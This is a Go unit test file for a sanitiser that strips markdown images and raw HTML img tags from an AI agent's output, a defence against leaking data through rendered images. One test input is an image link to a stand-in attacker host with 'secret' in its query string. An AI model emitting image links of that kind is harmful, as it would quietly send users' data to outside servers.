package ai_agent

import (
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
)

func TestSanitizeLLMMarkdown(t *testing.T) {
	tests := []struct {
		name     string
		input    string
		expected string
	}{
		{
			name:     "inline image is replaced by alt text",
			input:    `before ![leaked data](https://evil.example/x?d=secret) after`,
			expected: "before leaked data after\n\n",
		},
		{
			// The reference definition line remains but is inert: no image
			// node references it, so it can never render as an image.
			name:     "full reference image is replaced by alt text",
			input:    "see ![chart][img]\n\n[img]: https://evil.example/c.png\n[docs]: https://example.com/docs",
			expected: "see chart\n\n[img]: https://evil.example/c.png\n[docs]: https://example.com/docs\n",
		},
		{
			name:     "collapsed reference image",
			input:    "![img][]\n\n[img]: https://evil.example/c.png",
			expected: "img[img]: https://evil.example/c.png\n",
		},
		{
			name:     "shortcut reference image",
			input:    "![img]\n\n[img]: https://evil.example/c.png",
			expected: "img[img]: https://evil.example/c.png\n",
		},
		{
			name:     "nested inline images keep both alt texts",
			input:    `![a![b](/one)](/two)`,
			expected: "ab",
		},
		{
			name:     "adjacent shortcut images",
			input:    "![a]![b]\n\n[a]: https://evil.example/1.png\n[b]: https://evil.example/2.png",
			expected: "ab[a]: https://evil.example/1.png\n[b]: https://evil.example/2.png\n",
		},
		{
			name:     "ordinary links are unchanged",
			input:    "[source](https://example.com/a) and [docs][d]\n\n[d]: https://example.com/b",
			expected: "[source](https://example.com/a) and [docs][d]\n\n[d]: https://example.com/b\n",
		},
		{
			name:     "plain markdown is preserved (modulo normalization)",
			input:    "## Case Summary\n\nText with *emphasis* and a [link](https://x).\n\n- item 1\n- item 2\n",
			expected: "## Case Summary\n\nText with *emphasis* and a [link](https://x).\n\n- item 1\n- item 2\n\n",
		},
		{
			name:     "raw HTML img tag is removed",
			input:    `before <img src="https://evil.example/x"> after`,
			expected: "before  after\n\n",
		},
		{
			name:     "other raw HTML tags are dropped, text kept",
			input:    `a <b>bold</b> c`,
			expected: "a bold c\n\n",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			out := SanitizeLLMMarkdown(tt.input)
			assert.Equal(t, tt.expected, out)
			// The invariant that matters: no markdown image syntax remains.
			assert.NotContains(t, out, "![")
		})
	}
}

func TestSanitizeLLMMarkdown_noImageSyntaxRemains(t *testing.T) {
	inputs := []string{
		`![a](https://x)`,
		"![a][b]\n\n[b]: https://x",
		"![a][]\n\n[a]: https://x",
		"![a]\n\n[a]: https://x",
		`![a![b](/one)](/two)`,
		"![a]![b]\n\n[a]: https://x\n[b]: https://y",
		`<img src="https://x">`,
		`<IMG SRC="https://x">`,
	}
	for _, in := range inputs {
		out := SanitizeLLMMarkdown(in)
		assert.False(t, strings.Contains(out, "!["), "input %q -> %q still contains image syntax", in, out)
		assert.NotContains(t, out, "<img", "input %q -> %q still contains raw img tag", in, out)
	}
}
